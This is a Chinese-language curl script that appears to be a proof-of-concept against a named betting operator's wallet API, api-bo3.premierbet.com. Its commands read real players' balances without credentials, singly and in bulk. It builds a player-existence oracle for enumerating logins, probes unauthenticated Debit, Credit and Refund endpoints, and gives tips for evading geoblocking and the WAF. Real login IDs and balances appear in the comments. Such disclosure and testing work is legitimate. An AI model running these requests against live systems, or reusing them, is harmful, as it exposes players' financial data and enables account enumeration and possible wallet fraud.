# PremierBet api-bo3 XProGamingService.svc —— 第三实例零凭据钱包读取 + 写面无鉴权门
# 前置：零凭据（无 Cookie / 无 Authorization / 无 API Key）；系统代理环境保留 --noproxy '*'。
#      目标前置 AWS CloudFront，部分出口国家会被回 403 + 986B "blocked from your country" 页，重试或换出口即可，别判已修复。

H=api-bo3.<operator-domain>            # 本靶实测 api-bo3.premierbet.com
B="https://$H/Services/XProGamingService.svc"
J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'

# ── 1) 契约泄露：匿名取完整 WSDL（该分发实测 200 / 10407B / 13 op）
curl -sS --noproxy '*' -A "$UA" -o xprog3.wsdl -w 'wsdl=%{http_code} size=%{size_download}\n' "$B?wsdl"
grep -c '<wsdl:operation ' xprog3.wsdl          # 期望 13
grep -o '<wsdl:operation name="[^"]*"' xprog3.wsdl | sort -u
# 期望包含：PlayerGetBalance / PlayerGetBalances / Debit / Credit /
#           ProcessDebit / ProcessCredit / CancelTransaction / CancelRound / PerformRefund（+4 缩略图方法）
grep -o 'xsd:import namespace="[^"]*" location="[^"]*"' xprog3.wsdl
# location 全部指向 http://$H/Services/XProGamingService.svc?xsd=xsd0..3 → 本机独立部署，非反代复用
# 无 soap:address → 仅发布 WebHttp/POX(JSON) 通道

# ── 2) 入口判据：合成（含字母）Login 触发业务层格式校验，说明没有鉴权前置
curl -sS --noproxy '*' -A "$UA" -X POST "$B/PlayerGetBalance" -H "$J" \
  -d '{"Login":"3021305a","Session":"","OperatorId":0}' | tee r_fmt.json
# 期望 200 {"d":{"Data":null,"ErrorCode":-2,"HasErrors":true,
#           "Message":"Obligation field missing. Login parameter is not in correct format."}}
# 出现 401/403 即被鉴权拦，终止

# ── 3) 读真实玩家余额（本靶实测 3021298=56.38、3021307=3000.00、3021305/4079416=0）
for L in 3021298 3021307 3021305 4079416; do
  printf '%s ' "$L"
  curl -sS --noproxy '*' -A "$UA" -X POST "$B/PlayerGetBalance" -H "$J" \
    -d "{\"Login\":\"$L\",\"Session\":\"\",\"OperatorId\":0}"
  echo
done
# 期望 200 {"d":{"Data":[56.380000],"ErrorCode":0,"HasErrors":false,"Message":"Succesfull call."}}

# ── 4) 批量余额（规模化取数，一次多玩家）
curl -sS --noproxy '*' -A "$UA" -X POST "$B/PlayerGetBalances" -H "$J" \
  -d '{"Logins":["3021305","3021298","3021307","4079416"],"OperatorId":0}'
# 期望 200 {"d":{"Data":[{"Balance":0.0,"Login":"3021305"},{"Balance":56.38,"Login":"3021298"},
#                     {"Balance":3000.0,"Login":"3021307"},{"Balance":0.0,"Login":"4079416"}],"ErrorCode":0}}
# 注：批量里混入不存在的 Login → 整批 ErrorCode -1 "Unknown error."（不是逐条标记）

# ── 5) 玩家存在性 oracle（三分支，用于纯数字 Login 枚举）
#   Login=<纯数字不存在> → 200 ErrorCode -10 "Player not found."
#   Login=<纯数字存在>   → 200 ErrorCode 0 + Data[余额]
#   Login=<含非数字>     → 200 ErrorCode -2 "...not in correct format."
#   OperatorId=null      → 200 ErrorCode -2 "Obligatory field missing."（必填但不校验取值）
curl -sS --noproxy '*' -A "$UA" -X POST "$B/PlayerGetBalance" -H "$J" \
  -d '{"Login":"999999999","Session":"","OperatorId":0}'
# 期望 200 {"d":{"Data":null,"ErrorCode":-10,"HasErrors":true,"Message":"Player not found."}}

# ── 6) Session / OperatorId 不被校验：八组组合响应字节级一致
for S in "" "zzq"; do for O in 0 1 3 999; do
  curl -sS --noproxy '*' -A "$UA" -X POST "$B/PlayerGetBalance" -H "$J" \
    -d "{\"Login\":\"3021298\",\"Session\":\"$S\",\"OperatorId\":$O}" | md5sum
done; done
# 期望 8 个 md5 全同（本靶 4e65e2d46537...，Data 恒 56.380000）→ 无会话/租户维度门禁

# ── 7) 写操作面可达性（只用不存在 Login + Amount=0 + 合成 TransactionId，零资金动作）
post() { curl -sS --noproxy '*' -A "$UA" -o - -w ' [%{http_code}]' -X POST "$B/$1" -H "$J" -d "$2"; echo; }
post Debit           '{"Login":"999999999","Session":"ARTEX-NONEXIST","GameId":1,"RoundId":1,"Sequence":1,"Amount":0,"DebitDetails":"artexprobe","OperatorId":0}'
post Credit          '{"Login":"999999999","Session":"ARTEX-NONEXIST","GameId":1,"RoundId":1,"Sequence":1,"Amount":0,"CreditDetails":"artexprobe","OperatorId":0}'
post ProcessDebit    '{"Login":"999999999","Session":"ARTEX-NONEXIST","TransactionId":"ARTEX-NONEXIST-1","Amount":0,"OperatorId":0}'
post ProcessCredit   '{"Login":"999999999","Session":"ARTEX-NONEXIST","TransactionId":"ARTEX-NONEXIST-2","Amount":0,"OperatorId":0}'
post CancelTransaction '{"Login":"999999999","Session":"ARTEX-NONEXIST","Sequence":1,"OperatorId":0}'
post PerformRefund   '{"Login":"999999999","Session":"ARTEX-NONEXIST","TransactionId":"ARTEX-NONEXIST-3","Amount":0,"OperatorId":0}'
post CancelRound     '{"Logins":["999999999"],"OperatorId":0}'
# 期望：前六个 200 {"d":{"ErrorCode":-10,"HasErrors":true,"Message":"Player not found."}}
#       CancelRound → 200 ErrorCode -1 "Unknown error."
# 判据：200 + 业务错误体（无 401/403）＝ 请求已穿过鉴权进入钱包业务层，只因玩家不存在而止步

# ── 8) 阴性对照（防止把边缘页/WCF 404 页当成功）
curl -sS --noproxy '*' -o /dev/null -w 'dir=%{http_code} %{size_download}\n' "https://$H/Services/"
# 期望 403 / 1233B  <title>403 - Forbidden: Access is denied.</title>（IIS 拒绝目录列举）
for S in PaymentService UserService PlayerService GameService ReportService AuthService; do
  curl -sS --noproxy '*' -o /dev/null -w "$S=%{http_code} %{size_download}\n" "$B/../$S.svc?wsdl" 2>/dev/null
  curl -sS --noproxy '*' -o /dev/null -w "$S=%{http_code} %{size_download}\n" "https://$H/Services/$S.svc?wsdl"
done
# 期望 404 / 1935~1942B
curl -sS --noproxy '*' -o /dev/null -w 'basic=%{http_code} %{size_download}\n' -X POST "$B/basic" -H "$J" -d '{}'
# 期望 404 / 1565B（WCF "Service" 404 页）→ 该实例未发布 SOAP/basic 端点
curl -sS --noproxy '*' -o /dev/null -w 'root=%{http_code} %{size_download}\n' "https://$H/"
# 期望 403 / 1233B + x-powered-by: ASP.NET

# ── 9) 多实例判别（同族 api-bo* 不要用一个实例的结论覆盖）
# 同一批 Login 三处余额：api-bo 0.90/34.02/533.00/0.88；api-bo2 全 0.000000；api-bo3 0.00/56.38/3000.00/0.00
#   → 共用契约、三套独立钱包库
# 辅助确认：CloudFront 分发 id 不同 + WSDL 内 xsd:import 的 location 主机名指向各自域

# ── 判据小结
# 成立：?wsdl 200 且列出钱包 op；/<Op> POST 返回业务层 JSON（ErrorCode 非空）而非 401/403/挑战页
# 失败常见原因
#   · 200 但 body 是 919/986B 国家封锁页 → CloudFront 地域拦截，换出口 IP 重试
#   · 全站 403 → 边缘 WAF，补浏览器 UA、降频
#   · ?wsdl 404 而 /<Op> 有业务响应 → 仅关闭 WSDL 发布，按 op 名直接打
#   · ErrorCode -2 被误读成「玩家不存在」→ 那是 Login 格式校验，Login 必须纯数值字符串
#   · 首页 403/404/空白 IIS 页 → 不代表服务不存在，必须补 /Services/*.svc?wsdl 探针
#   · 判成同一实例 → 用分发 id + xsd:import location + 同 Login 余额差异三重对比

# ── 危害边界
# 匿名态没有有效 Session，写操作全部止步于「Player not found」/模型校验，实测未发生资金变动。
# 本条坐实的是：鉴权门缺失 + 纯数值 Login 的玩家存在性 oracle + 零凭据余额读取（含批量）；
# 真实扣款/入账还需有效 session 与 operator 契约。取证只用合成 Login / TransactionId、Amount=0。